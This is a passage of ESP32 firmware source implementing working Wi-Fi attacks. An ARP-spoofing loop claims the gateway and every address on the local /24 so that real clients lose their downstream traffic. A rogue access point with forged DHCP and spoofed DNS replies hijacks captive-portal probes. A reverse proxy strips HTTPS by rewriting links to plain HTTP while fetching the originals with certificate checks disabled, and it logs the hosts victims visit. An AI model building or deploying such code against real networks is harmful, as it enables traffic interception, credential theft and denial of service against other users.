  if (WiFi.status() != WL_CONNECTED) { apnActive = false; return false; }
  WiFi.setSleep(false);
  esp_wifi_set_ps(WIFI_PS_NONE);
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  WiFi.macAddress(myMac);
  memcpy(ownMac, myMac, 6);
  apnMyIp = ipToU32(WiFi.localIP());
  apnGwIp = ipToU32(WiFi.gatewayIP());
  apnHaveGw = false;
  apnSent = apnBad = 0;
  apnRr = 1;
  prefs.putString("ssid", ap.ssid);
  prefs.putString("pass", pass);
  passSave(ap.ssid, pass);
  apnActive = true;
  Serial.printf("[apn] up ip=%u.%u.%u.%u gw=%u.%u.%u.%u ch=%d\n",
                (unsigned)(apnMyIp & 0xFF), (unsigned)((apnMyIp >> 8) & 0xFF),
                (unsigned)((apnMyIp >> 16) & 0xFF), (unsigned)((apnMyIp >> 24) & 0xFF),
                (unsigned)(apnGwIp & 0xFF), (unsigned)((apnGwIp >> 8) & 0xFF),
                (unsigned)((apnGwIp >> 16) & 0xFF), (unsigned)((apnGwIp >> 24) & 0xFF),
                (int)WiFi.channel());
  return true;
}

static void apnStop() {
  apnActive = false;
  WiFi.disconnect();
  WiFi.mode(WIFI_STA);
}

static void apnTick() {
  if (!apnActive) return;
  static uint32_t last = 0;
  if (millis() - last < 180) return;
  last = millis();
  uint8_t bc[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
  // 1) everybody: "the gateway address lives at my MAC"
  apnSend(bc, apnGwIp, bc, apnGwIp);
  // 2) shotgun: claim every host address on our /24 as ours, so the router
  //    also stops delivering downstream traffic to the real clients
  uint32_t net = apnGwIp & 0xFFFFFF00u;
  for (int i = 0; i < 12; i++) {
    if (++apnRr > 254) apnRr = 1;
    uint32_t ip = net | (uint32_t)apnRr;
    if (ip == apnMyIp || ip == apnGwIp) continue;
    apnSend(bc, ip, bc, ip);
  }
  if (apnHaveGw) apnSend(apnGwMac, apnGwIp, apnGwMac, apnGwIp);
  static uint32_t lastLog = 0;
  if (millis() - lastLog > 2000) {
    lastLog = millis();
    Serial.printf("[apn] sent=%lu bad=%u rssi=%d ch=%d\n", (unsigned long)apnSent,
                  (unsigned)apnBad, (int)WiFi.RSSI(), (int)WiFi.channel());
  }
}


// ================================================== MITM: AP + STA, DNS / HTTP
#define SITES_PATH "/cyd/sites.jsonl"
#define SITE_MAX   12
#define MIT_LOG_N  24

static bool     mitActive = false;
static bool     mitRedirect = false;
static char     mitTarget[96] = "http://www.baidu.com/";
static char     mitSsidOv[33] = "";   // debug: broadcast a different SSID than the upstream
static WiFiServer mitHttp(80);
static uint32_t mitDnsN = 0, mitHttpN = 0;
static char     mitLog[MIT_LOG_N][40];
static uint8_t  mitLogKind[MIT_LOG_N];
static int      mitHead = 0, mitCount = 0;

static char     siteName[SITE_MAX][20];
static char     siteUrl[SITE_MAX][88];
static int      siteCount = 0;
static int      siteSel = 0;

static void mitLogPush(const char* t, uint8_t kind) {
  strncpy(mitLog[mitHead], t, sizeof(mitLog[0]) - 1);
  mitLog[mitHead][sizeof(mitLog[0]) - 1] = 0;
  mitLogKind[mitHead] = kind;
  mitHead = (mitHead + 1) % MIT_LOG_N;
  if (mitCount < MIT_LOG_N) mitCount++;
}

// i = 0 -> newest
static const char* mitLogAt(int i) {
  if (i < 0 || i >= mitCount) return "";
  int idx = (mitHead - 1 - i + MIT_LOG_N * 2) % MIT_LOG_N;
  return mitLog[idx];
}
static uint8_t mitLogKindAt(int i) {
  if (i < 0 || i >= mitCount) return 0;
  return mitLogKind[(mitHead - 1 - i + MIT_LOG_N * 2) % MIT_LOG_N];
}

static void jsonField(const char* ln, const char* key, char* out, int outN) {
  out[0] = 0;
  const char* p = strstr(ln, key);
  if (!p) return;
  p += strlen(key);
  while (*p && *p != ':') p++;
  if (*p == ':') p++;
  while (*p == ' ' || *p == '"' || *p == '\t') p++;
  int o = 0;
  while (*p && *p != '"' && *p != ',' && *p != '}' && o < outN - 1) out[o++] = *p++;
  out[o] = 0;
}

static void loadSites() {
  siteCount = 0;
  if (!sdOk) return;
  File f = SD.open(SITES_PATH, FILE_READ);
  if (!f) { Serial.println("[mit] no sites.jsonl"); return; }
  while (f.available() && siteCount < SITE_MAX) {
    String ln = f.readStringUntil('\n');
    if (ln.length() < 8 || ln[0] == '#') continue;
    char nm[20], ur[88];
    jsonField(ln.c_str(), "\"name\"", nm, sizeof(nm));
    jsonField(ln.c_str(), "\"url\"", ur, sizeof(ur));
    if (!ur[0]) continue;
    if (!nm[0]) { strncpy(nm, ur, sizeof(nm) - 1); nm[sizeof(nm) - 1] = 0; }
    strncpy(siteName[siteCount], nm, sizeof(siteName[0]) - 1);
    siteName[siteCount][sizeof(siteName[0]) - 1] = 0;
    strncpy(siteUrl[siteCount], ur, sizeof(siteUrl[0]) - 1);
    siteUrl[siteCount][sizeof(siteUrl[0]) - 1] = 0;
    siteCount++;
  }
  f.close();
  Serial.printf("[mit] sites=%d\n", siteCount);
  if (siteCount) snprintf(mitTarget, sizeof(mitTarget), "%s", siteUrl[siteSel < siteCount ? siteSel : 0]);
}

static void dnsName(const uint8_t* q, int qLen, char* out, int outN) {
  int p = 12, o = 0;
  out[0] = 0;
  if (qLen < 13) return;
  while (p < qLen && q[p] && o < outN - 2) {
    int l = q[p];
    if (l > 63 || p + 1 + l > qLen) break;
    if (o) out[o++] = '.';
    for (int i = 0; i < l && o < outN - 2; i++) out[o++] = (char)q[p + 1 + i];
    p += 1 + l;
  }
  out[o] = 0;
}

// answer every A query with our own AP address
// ------------------------------------------------------- relay (MAC bridge)
// Clients get real-subnet addresses, our softAP lives in that same subnet.
// We answer ARP for the router on the AP side and claim each client IP on the
// STA side, then translate MACs frame by frame.  IP headers are never touched,
// so any protocol (TCP/UDP/ICMP/whatever) passes through unmodified.
#define REL_MAX 16
static uint32_t relMyIp = 0, relMask = 0, relGwIp = 0, relApIp = 0;
static uint8_t  relStaMac[6], relApMac[6], relGwMac[6];
static bool     relGwMacOk = false;
static uint32_t relFwd = 0, relBack = 0, relDrop = 0, relDhcpN = 0;
static uint32_t relSeen = 0, relLlc = 0;
struct RelHost { uint32_t ip; uint8_t mac[6]; };
static RelHost relHosts[REL_MAX];
static int      relHostN = 0;
static const uint8_t relBcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
static const uint8_t relZero[6]  = {0,0,0,0,0,0};

static uint32_t ip4get(const uint8_t* p) {
  return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}
static void ip4put(uint8_t* p, uint32_t v) {
  p[0] = (uint8_t)(v >> 24); p[1] = (uint8_t)(v >> 16); p[2] = (uint8_t)(v >> 8); p[3] = (uint8_t)v;
}
#define B0(v) ((uint8_t)((v) >> 24))
#define B1(v) ((uint8_t)((v) >> 16))
#define B2(v) ((uint8_t)((v) >> 8))
#define B3(v) ((uint8_t)(v))
static uint8_t* relMacFor(uint32_t ip) {
  for (int i = 0; i < relHostN; i++) if (relHosts[i].ip == ip) return relHosts[i].mac;
  return NULL;
}
static void relLearn(uint32_t ip, const uint8_t* mac) {
  if (!ip || ip == relMyIp || ip == relApIp || ip == relGwIp) return;
  if ((mac[0] & 1) || !memcmp(mac, relZero, 6)) return;
  for (int i = 0; i < relHostN; i++) if (relHosts[i].ip == ip) { memcpy(relHosts[i].mac, mac, 6); return; }
  if (relHostN < REL_MAX) { relHosts[relHostN].ip = ip; memcpy(relHosts[relHostN].mac, mac, 6); relHostN++; }
  else { memmove(&relHosts[0], &relHosts[1], sizeof(RelHost) * (REL_MAX - 1));
         relHosts[REL_MAX-1].ip = ip; memcpy(relHosts[REL_MAX-1].mac, mac, 6); }
}
static void relTxEth(wifi_interface_t ifx, const uint8_t* frame, int len) {
  if (len < 14 || len > 1524) return;
  if (esp_wifi_internal_tx(ifx, (void*)frame, (uint16_t)len) != ESP_OK) relDrop++;
}
static int relBuildArp(uint8_t* f, const uint8_t* dst, const uint8_t* src, uint16_t oper,
                       const uint8_t* sha, uint32_t spa, const uint8_t* tha, uint32_t tpa) {
  memcpy(f, dst, 6); memcpy(f + 6, src, 6);
  f[12] = 0x08; f[13] = 0x06;
  f[14] = 0; f[15] = 1; f[16] = 0x08; f[17] = 0; f[18] = 6; f[19] = 4;
  f[20] = (uint8_t)(oper >> 8); f[21] = (uint8_t)(oper & 0xFF);
  memcpy(f + 22, sha, 6); ip4put(f + 28, spa);
  memcpy(f + 32, tha, 6); ip4put(f + 38, tpa);
  return 42;
}
// tell the router: "IP lives at my STA MAC"
static void relClaim(uint32_t ip) {
  uint8_t f[64];
  const uint8_t* dst = relGwMacOk ? relGwMac : relBcast;
  relTxEth(WIFI_IF_STA, f, relBuildArp(f, dst, relStaMac, 2, relStaMac, ip, relGwMacOk ? relGwMac : relBcast, relGwIp));
}

// promiscuous listener: parse 802.11 data frames from both roles and relay them
static void relSniff(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!mitActive) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  int len = (int)p->rx_ctrl.sig_len - 4;              // drop FCS
  if (len < 34 || (f[0] & 0x0C) != 0x08) return;      // data frames only
  bool tods = (f[1] & 0x01) != 0, fromds = (f[1] & 0x02) != 0;
  if (tods && fromds) return;                          // WDS / 4-address
  int hdr = 24;
  if ((f[0] & 0xF0) == 0x80) hdr += 2;                 // QoS
  if (f[1] & 0x80) hdr += 4;                           // +HTC
  const uint8_t* a1 = f + 4;
  const uint8_t* a2 = f + 10;
  const uint8_t* a3 = f + 16;
  if (!memcmp(a2, relApMac, 6) || !memcmp(a2, relStaMac, 6)) return;   // our own tx
  int pl = hdr + 8;                                    // LLC/SNAP
  if (len < pl + 20) return;
  const uint8_t* llc = f + hdr;
  relSeen++;
  if (relSeen <= 4) {
    Serial.printf("[rel] raw len=%d a1=%02X%02X a2=%02X%02X tods=%d fromds=%d pl=%02X%02X%02X%02X%02X%02X\n",
                  len, a1[0], a1[1], a2[0], a2[1], (int)tods, (int)fromds,
                  llc[0], llc[1], llc[2], llc[3], llc[4], llc[5]);
  }
  if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03) return;
  relLlc++;
  uint16_t etype = (uint16_t)((llc[6] << 8) | llc[7]);
  const uint8_t* pay = f + pl;
  int payLen = len - pl;
  if (payLen > 1500) return;
  uint8_t eth[1524];
  memcpy(eth + 14, pay, payLen);
  eth[12] = (uint8_t)(etype >> 8); eth[13] = (uint8_t)(etype & 0xFF);

  if (tods) {                                          // client -> router
    if (etype == 0x0800 && payLen >= 20) relLearn(ip4get(pay + 12), a2);
    else if (etype == 0x0806 && payLen >= 28) relLearn(ip4get(pay + 14), pay + 8);
    if (etype == 0x0806 && payLen >= 28 && pay[7] == 1 && ip4get(pay + 24) == relGwIp) {
      uint8_t arp[64];                                 // ARP request for the gateway
      relTxEth(WIFI_IF_AP, arp, relBuildArp(arp, a2, relApMac, 2, relApMac, relGwIp, pay + 8, ip4get(pay + 14)));
    }
    if ((a3[0] & 1) || !memcmp(a3, relApMac, 6)) return;   // broadcast / addressed to our stack
    const uint8_t* dst = relGwMacOk ? relGwMac : a3;
    memcpy(eth, dst, 6); memcpy(eth + 6, relStaMac, 6);
    relFwd++;
    relTxEth(WIFI_IF_STA, eth, 14 + payLen);
  } else if (fromds) {                                 // router -> client
    if (!relGwMacOk) { memcpy(relGwMac, a2, 6); relGwMacOk = true; }
    if (etype == 0x0806 && payLen >= 28 && pay[7] == 2 && ip4get(pay + 14) == relGwIp) {
      memcpy(relGwMac, pay + 8, 6); relGwMacOk = true;
    }
    if (etype != 0x0800 || payLen < 20) return;
    if (memcmp(a1, relStaMac, 6) != 0 && memcmp(a1, relBcast, 6) != 0) return;
    uint8_t* cm = relMacFor(ip4get(pay + 16));
    if (!cm) { relDrop++; return; }
    memcpy(eth, cm, 6); memcpy(eth + 6, relApMac, 6);
    relBack++;
    relTxEth(WIFI_IF_AP, eth, 14 + payLen);
  }
}

static uint32_t relSum(const uint8_t* d, int n, uint32_t sum) {
  for (int i = 0; i + 1 < n; i += 2) sum += ((uint32_t)d[i] << 8) | d[i + 1];
  if (n & 1) sum += ((uint32_t)d[n - 1] << 8);
  return sum;
}
static uint16_t relFold(uint32_t sum) {
  while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
  return (uint16_t)(~sum);
}
// raw IPv4/UDP frame out of the softAP (bypasses lwIP routing ambiguity)
static esp_err_t relSendUdp(const uint8_t* dstMac, uint32_t srcIp, uint16_t sport,
                       uint32_t dstIp, uint16_t dport, const uint8_t* pay, int plen) {
  if (plen < 0 || plen > 1472) return ESP_FAIL;
  uint8_t f[14 + 20 + 8 + 1472];
  memcpy(f, dstMac, 6); memcpy(f + 6, relApMac, 6);
  f[12] = 0x08; f[13] = 0x00;
  uint8_t* ip = f + 14;
  int iplen = 20 + 8 + plen;
  memset(ip, 0, 20);
  ip[0] = 0x45; ip[2] = (uint8_t)(iplen >> 8); ip[3] = (uint8_t)iplen;
  ip[8] = 64; ip[9] = 17;
  ip4put(ip + 12, srcIp); ip4put(ip + 16, dstIp);
  uint16_t c = relFold(relSum(ip, 20, 0));
  ip[10] = (uint8_t)(c >> 8); ip[11] = (uint8_t)c;
  uint8_t* udp = ip + 20;
  udp[0] = (uint8_t)(sport >> 8); udp[1] = (uint8_t)sport;
  udp[2] = (uint8_t)(dport >> 8); udp[3] = (uint8_t)dport;
  udp[4] = (uint8_t)((8 + plen) >> 8); udp[5] = (uint8_t)(8 + plen);
  udp[6] = 0; udp[7] = 0;
  if (plen) memcpy(udp + 8, pay, plen);
  esp_err_t rc = esp_wifi_internal_tx(WIFI_IF_AP, f, (uint16_t)(14 + iplen));
  return rc;
}

static void relTick() {
  if (!mitActive) return;
  static uint32_t tGw = 0, tClaim = 0, tLog = 0, rr = 0;
  if (!relGwMacOk && millis() - tGw > 2000) {          // ask who has the gateway
    uint8_t f[64];
    relTxEth(WIFI_IF_STA, f, relBuildArp(f, relBcast, relStaMac, 1, relStaMac, relMyIp, relZero, relGwIp));
    tGw = millis();
  }
  if (relHostN && millis() - tClaim > 1500) {          // keep the router's ARP fresh
    int n = (relHostN < 4) ? relHostN : 4;
    for (int i = 0; i < n; i++) relClaim(relHosts[(rr + i) % relHostN].ip);
    rr = (rr + n) % (relHostN ? relHostN : 1);
    tClaim = millis();
  }
  if (millis() - tLog > 5000) {
    tLog = millis();
    Serial.printf("[rel] fwd=%lu back=%lu drop=%lu seen=%lu llc=%lu hosts=%d gw=%d\n",
                  (unsigned long)relFwd, (unsigned long)relBack, (unsigned long)relDrop, (unsigned long)relSeen, (unsigned long)relLlc,
                  relHostN, (int)relGwMacOk);
  }
}

static void mitDnsAnswer(const uint8_t* q, int qLen, const uint8_t* cm, uint32_t cip, uint16_t cport) {
  if (qLen < 12) return;
  uint8_t out[512];
  int len = qLen > 500 ? 500 : qLen;
  memcpy(out, q, len);
  out[2] |= 0x80;
  out[2] |= 0x04;
  out[6] = 0; out[7] = 1;
  out[8] = 0; out[9] = 0; out[10] = 0; out[11] = 0;
  int p = 12;
  while (p < len && out[p] != 0) {
    if ((out[p] & 0xC0) == 0xC0) { p += 2; break; }
    p += 1 + out[p];
  }
  if (p < len && out[p] == 0) p++;
  int qt = (p + 2 <= len) ? ((out[p] << 8) | out[p + 1]) : 1;   // qtype
  p += 4;
  if (p + 16 > (int)sizeof(out)) return;
  if (qt != 1) {                     // AAAA/other: NOERROR, no answer -> client retries with A
    static const uint8_t bc1[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    out[6] = 0; out[7] = 0;
    relSendUdp(cm ? cm : bc1, relApIp, 53, cip ? cip : 0xFFFFFFFFu, cport ? cport : 53, out, p - 4);
    return;
  }
  out[p++] = 0xC0; out[p++] = 0x0C;
  out[p++] = 0x00; out[p++] = 0x01;
  out[p++] = 0x00; out[p++] = 0x01;
  out[p++] = 0; out[p++] = 0; out[p++] = 0; out[p++] = 20;
  out[p++] = 0x00; out[p++] = 0x04;
  ip4put(out + p, relApIp); p += 4;
  static const uint8_t bc2[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  relSendUdp(cm ? cm : bc2, relApIp, 53, cip ? cip : 0xFFFFFFFFu, cport ? cport : 53, out, p);
}

static void mitDnsForward(const uint8_t* q, int qLen, const uint8_t* cm, uint32_t cip, uint16_t cport) {
  WiFiUDP up;
  if (!up.begin(0)) return;
  up.beginPacket(IPAddress(223, 5, 5, 5), 53);
  up.write(q, qLen);
  up.endPacket();
  uint32_t t0 = millis();
  while (millis() - t0 < 350) {
    int n = up.parsePacket();
    if (n > 12) {
      uint8_t buf[512];
      int rd = up.read(buf, sizeof(buf));
      if (rd > 12) {
        static const uint8_t bc3[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        relSendUdp(cm ? cm : bc3, relApIp, 53, cip, cport ? cport : 53, buf, rd);
      }
      break;
    }
    delay(1);
  }
  up.stop();
}

static void mitDhcp(const uint8_t* req, int reqLen, uint8_t msgType) {
  if (reqLen < 240 || req[0] != 1) return;
  uint8_t out[300];
  memset(out, 0, sizeof(out));
  out[0] = 2; out[1] = 1; out[2] = 6;
  memcpy(out + 4, req + 4, 4);
  out[10] = 0x80; out[11] = 0x00;
  uint32_t reqIp = 0;
  int o = 240;
  while (o + 1 < reqLen && req[o] != 255) {
    int id = req[o], ln = req[o + 1];
    if (id == 50 && ln == 4) reqIp = ip4get(req + o + 2);
    if (ln <= 0) break;
    o += 2 + ln;
  }
  uint32_t host = 0;
  if (reqIp && ((reqIp & relMask) == (relApIp & relMask)) && reqIp != relApIp)
    host = reqIp;
  if (!host) host = (relApIp & relMask) | (uint32_t)(100 + (relDhcpN++ % 60));
  ip4put(out + 16, host);
  memcpy(out + 28, req + 28, 6);
  out[236] = 0x63; out[237] = 0x82; out[238] = 0x53; out[239] = 0x63;
  int p = 240;
  out[p++] = 53; out[p++] = 1; out[p++] = msgType;
  out[p++] = 54; out[p++] = 4; ip4put(out + p, relApIp); p += 4;      // dhcp server = us
  out[p++] = 1;  out[p++] = 4; ip4put(out + p, relMask); p += 4;      // subnet mask
  out[p++] = 51; out[p++] = 4; out[p++] = 0; out[p++] = 0; out[p++] = 0x02; out[p++] = 0x58;
  out[p++] = 3;  out[p++] = 4; ip4put(out + p, relApIp); p += 4;      // router = us
  out[p++] = 6;  out[p++] = 4; ip4put(out + p, relApIp); p += 4;      // dns = us
  out[p++] = 255;
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  esp_err_t rc = relSendUdp(bc, relApIp, 67, 0xFFFFFFFFu, 68, out, p);
  Serial.printf("[mit] dhcp tx mt=%d yi=%u.%u.%u.%u len=%d rc=%d\n", (int)msgType,
                (unsigned)out[16], (unsigned)out[17], (unsigned)out[18], (unsigned)out[19], p, (int)rc);
}

// fetch the redirect target through our STA link and stream it to the client,
// so the rewrite works even when the client has no other route to the internet
// ---- reverse proxy: makes the configured page actually render --------------
// The client has no internet of its own: every object the page needs must be
// fetched by us and handed back.  Because the client speaks plain HTTP to our
// AP we can rewrite https:// links in HTML/CSS/JS to
//   http://<our-ip>/s/<host>/<path>
// and serve that path with a real TLS fetch, keeping page fidelity.
// Buffers live on the heap: DRAM BSS is already tight, and they are only used
// while a request is being served.
#define PBUF_N 32768
#define PBUF2_N 20480
static char* pbuf = nullptr;    // upstream fetch buffer
static char* pbuf2 = nullptr;   // rewrite output buffer

static bool mitBufs() {
  if (!pbuf) pbuf = (char*)malloc(PBUF_N);
  if (!pbuf2) pbuf2 = (char*)malloc(PBUF2_N);
  return pbuf && pbuf2;
}
static char mitBase[32] = "http://192.168.4.1";
static int  mitLastStatus = 0;
static int  mitNavN = 0, mitObjN = 0;

static bool mitTextish(const char* ct) {
  if (!ct || !ct[0]) return true;
  return strstr(ct, "text/") || strstr(ct, "json") || strstr(ct, "javascript") ||
         strstr(ct, "xml") || strstr(ct, "ecmascript");
}

static const char* mitHdrFind(const char* a, const char* end, const char* key) {
  int kl = strlen(key);
  for (const char* p = a; p + kl < end; p++) {
    if (p == a || p[-1] == '\n') {
      bool ok = true;
      for (int i = 0; i < kl; i++) {
        char x = p[i], y = key[i];
        if (x >= 'A' && x <= 'Z') x += 32;
        if (y >= 'A' && y <= 'Z') y += 32;
        if (x != y) { ok = false; break; }
      }
      if (ok) {
        const char* v = p + kl;
        if (*v == ':') { v++; while (*v == ' ') v++; return v; }
      }
    }
  }
  return NULL;
}

// copy with https://<host> -> http://<board>/s/<host>
static int mitRewrite(char* dst, int dstCap, const char* src, int len) {
  int o = 0;
  const char* p = src;
  const char* end = src + len;
  int bl = strlen(mitBase);
  while (p < end) {
    if (p + 8 <= end && !memcmp(p, "https://", 8)) {
      if (o + bl + 3 + 8 >= dstCap) break;
      memcpy(dst + o, mitBase, bl); o += bl;
      memcpy(dst + o, "/s/", 3);   o += 3;
      p += 8;
      continue;
    }
    if (o + 1 >= dstCap) break;
    dst[o++] = *p++;
  }
  return o;
}

static void mitSendObj(WiFiClient& c, int status, const char* ct, char* body, int blen) {
  char hdr[240];
  int hl = snprintf(hdr, sizeof(hdr),
                    "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\n"
                    "Cache-Control: no-store\r\nConnection: close\r\n\r\n",
                    status, (ct && ct[0]) ? ct : "application/octet-stream", blen);
  c.write((const uint8_t*)hdr, hl);
  if (blen > 0) c.write((const uint8_t*)body, blen);
}

// fetch one object; rewrite=true only for textual payloads
static int mitFetch(WiFiClient& c, const char* host, const char* path, bool tls, bool rewrite) {
  mitLastStatus = 0;
  if (!mitBufs()) return -1;
  if (WiFi.status() != WL_CONNECTED) return -1;
  WiFiClient* up = tls ? (WiFiClient*)new WiFiClientSecure() : (WiFiClient*)new WiFiClient();
  if (!up) return -1;
  if (tls) ((WiFiClientSecure*)up)->setInsecure();
  up->setTimeout(8000);
  if (!up->connect(host, tls ? 443 : 80)) { delete up; return -1; }
  char req[360];
  int rl = snprintf(req, sizeof(req),
                    "GET %s HTTP/1.0\r\nHost: %s\r\n"
                    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36\r\n"
                    "Accept: */*\r\nAccept-Language: zh-CN,zh;q=0.9\r\nConnection: close\r\n\r\n",
                    path, host);
  up->write((const uint8_t*)req, rl);
  int n = 0;
  uint32_t t0 = millis(), last = t0;
  while (n < PBUF_N - 1 && millis() - t0 < 12000) {
    int av = up->available();
    if (av > 0) {
      // Read in small chunks: large reads straight into the heap buffer have
      // been seen to corrupt the mbedtls heap on this core revision.
      uint8_t chunk[512];
      int want = av > (int)sizeof(chunk) ? (int)sizeof(chunk) : av;
      if (want > PBUF_N - 1 - n) want = PBUF_N - 1 - n;
      int got = up->read(chunk, want);
      if (got > 0) { memcpy(pbuf + n, chunk, got); n += got; last = millis(); }
    } else {
      if (!up->connected()) break;
      if (millis() - last > 6000) break;
      delay(3);
    }
  }
  up->stop();
  delete up;
  if (n <= 0) return -1;
  pbuf[n] = 0;
  char* hend = strstr(pbuf, "\r\n\r\n");
  if (!hend) return -1;
  int status = 200;
  if (!strncmp(pbuf, "HTTP/", 5)) {
    const char* sp = strchr(pbuf, ' ');
    if (sp) status = atoi(sp + 1);
  }
  mitLastStatus = status;
  char ct[48] = "";
  const char* ctv = mitHdrFind(pbuf, hend, "content-type");
  if (ctv) { int i = 0; while (ctv[i] && ctv[i] != '\r' && ctv[i] != '\n' && i < 47) { ct[i] = ctv[i]; i++; } ct[i] = 0; }
  // follow one redirect so the browser is not asked to reach an origin it cannot
  if (status >= 300 && status < 400) {
    const char* lv = mitHdrFind(pbuf, hend, "location");
    if (lv) {
      char loc[120];
      int i = 0;
      while (lv[i] && lv[i] != '\r' && lv[i] != '\n' && i < 119) { loc[i] = lv[i]; i++; }
      loc[i] = 0;
      if (!strncmp(loc, "https://", 8) || !strncmp(loc, "http://", 7)) {
        bool t2 = !strncmp(loc, "https://", 8);
        const char* h2 = loc + (t2 ? 8 : 7);
        char hb[64]; int hi = 0;
        while (h2[hi] && h2[hi] != '/' && hi < 63) { hb[hi] = h2[hi]; hi++; }
        hb[hi] = 0;
        const char* p2 = (h2[hi] == '/') ? h2 + hi : "/";
        if (hb[0]) return mitFetch(c, hb, p2, t2, rewrite);
      }
    }
  }
  char* body = hend + 4;
  int blen = n - (int)(body - pbuf);
  if (blen < 0) blen = 0;
  mitObjN++;
  char* outp = body;
  int outLen = blen;
  if (rewrite && mitTextish(ct)) {
    outLen = mitRewrite(pbuf2, PBUF2_N, body, blen);
    outp = pbuf2;
  }
  mitSendObj(c, status < 400 ? 200 : status, ct, outp, outLen);
  return outLen;
}

// absolute URL (http/https) -> mitFetch
static int mitProxyGet(WiFiClient& c, const char* url) {
  bool tls = !strncmp(url, "https://", 8);
  const char* h = url + (tls ? 8 : (url[0] == 'h' ? 7 : 0));
  char host[64]; int i = 0;
  while (h[i] && h[i] != '/' && i < 63) { host[i] = h[i]; i++; }
  host[i] = 0;
  const char* path = (h[i] == '/') ? h + i : "/";
  if (!host[0]) return -1;
  int r = mitFetch(c, host, path, tls, true);
  Serial.printf("[mit] proxy %s%s %s bytes=%d\n", host, path, tls ? "tls" : "tcp", r);
  return r;
}

// subresource of whatever page the client is looking at: same origin, unknown
// scheme -> plain tcp first, tls on failure
static int mitPassthrough(WiFiClient& c, const char* host, const char* path) {
  if (!host[0]) return -1;
  int r = mitFetch(c, host, path, false, true);
  if (r <= 0 || mitLastStatus == 0 || mitLastStatus >= 400) r = mitFetch(c, host, path, true, true);
  return r;
}

// Board side self test of the reverse proxy: fetch a url, rewrite it, report sizes.
static void mitSelfTest(const char* url) {
  if (!mitBufs()) { Serial.println("[G] no bufs"); return; }
  bool tls = !strncmp(url, "https://", 8);
  const char* h = url + (tls ? 8 : (strncmp(url, "http://", 7) ? 0 : 7));
  char host[64]; int i = 0;
  while (h[i] && h[i] != '/' && i < 63) { host[i] = h[i]; i++; }
  host[i] = 0;
  const char* path = (h[i] == '/') ? h + i : "/";
  if (!host[0]) { Serial.println("[G] bad url"); return; }
  Serial.printf("[G] fetch %s%s tls=%d heap=%u\n", host, path, tls, (unsigned)ESP.getFreeHeap());
  int r = mitFetch(*(new WiFiClient()), host, path, tls, true);
  Serial.printf("[G] status=%d sent=%d objs=%d\n", mitLastStatus, r, mitObjN);
  if (r > 0) {
    int sub = 0;
    for (int k = 0; k + 7 < r; k++) if (!memcmp(pbuf2 + k, "/s/", 3)) sub++;
    Serial.printf("[G] rewritten /s/ links=%d first=%d\n", sub, r);
    Serial.print("[G] head: ");
    for (int k = 0; k < 120 && k < r; k++) { char ch = pbuf2[k]; if (ch < 32) ch = ' '; Serial.print(ch); }
    Serial.println();
  }
}

static void mitHttpServe() {
  if (!mitHttp.hasClient()) return;
  WiFiClient c = mitHttp.available();
  if (!c) return;
  char buf[420];
  int n = 0;
  uint32_t t0 = millis();
  while (n < (int)sizeof(buf) - 1 && millis() - t0 < 400) {
    while (c.available() && n < (int)sizeof(buf) - 1) buf[n++] = (char)c.read();
    if (n >= 4 && !memcmp(buf + n - 4, "\r\n\r\n", 4)) break;
    delay(2);
  }
  buf[n] = 0;
  char host[64] = "", path[48] = "";
  const char* hp = strstr(buf, "Host: ");
  if (hp) { hp += 6; int o = 0; while (*hp && *hp != '\r' && *hp != '\n' && o < 63) host[o++] = *hp++; host[o] = 0; }
  const char* sp = strchr(buf, ' ');
  if (sp) { sp++; int o = 0; while (*sp && *sp != ' ' && o < 47) path[o++] = *sp++; path[o] = 0; }
  char rec[40];
  if (host[0]) snprintf(rec, sizeof(rec), "%s", host);
  else snprintf(rec, sizeof(rec), "GET %s", path);
  mitLogPush(rec, 1);
  mitHttpN++;
  bool probe = (!strcmp(path, "/connecttest.txt") || !strcmp(path, "/ncsi.txt") ||
                !strcmp(path, "/generate_204") || !strcmp(path, "/gen_204") ||
                !strcmp(path, "/hotspot-detect.html") || !strcmp(path, "/redirect") ||
                !strcmp(path, "/success.txt") || !strncmp(path, "/connecttest", 12) ||
                !strncmp(path, "/library/test", 13));
  bool portal = (!strcmp(path, "/__cyd"));
  Serial.printf("[mit] http %s%s -> %s\n", host, path,
                probe ? "captive" : (portal ? "portal" : (mitRedirect ? mitTarget : "(block)")));
  if (probe) {                                  // OS captive-portal probe -> open our page over plain http
    // Do not redirect straight to the configured site: if it is https the captive
    // browser hits a certificate error instead of rendering the page.
    char rsp[240];
    int l = snprintf(rsp, sizeof(rsp),
                     "HTTP/1.1 302 Found\r\nLocation: http://%u.%u.%u.%u/__cyd\r\n"
                     "Content-Length: 0\r\nConnection: close\r\n\r\n",
                     (unsigned)B0(relApIp), (unsigned)B1(relApIp),
                     (unsigned)B2(relApIp), (unsigned)B3(relApIp));
    c.write((const uint8_t*)rsp, l);
    delay(10);
    c.stop();
    return;
  }
  // "/s/<host>/<path>" = an object we rewrote from https://, fetch it over TLS
  if (!strncmp(path, "/s/", 3)) {
    const char* q = path + 3;
    char h2[64]; int hi = 0;
    while (q[hi] && q[hi] != '/' && hi < 63) { h2[hi] = q[hi]; hi++; }
    h2[hi] = 0;
    const char* p2 = (q[hi] == '/') ? q + hi : "/";
    if (h2[0] && mitFetch(c, h2, p2, true, true) > 0) { c.stop(); return; }
    mitSendObj(c, 204, "text/plain", (char*)"", 0);
    c.stop();
    return;
  }
  // A navigation is the top level document; everything else (css/js/img/font)
  // belongs to that document and must be reverse proxied, not redirected.
  bool nav = (!strcmp(path, "/__cyd"));
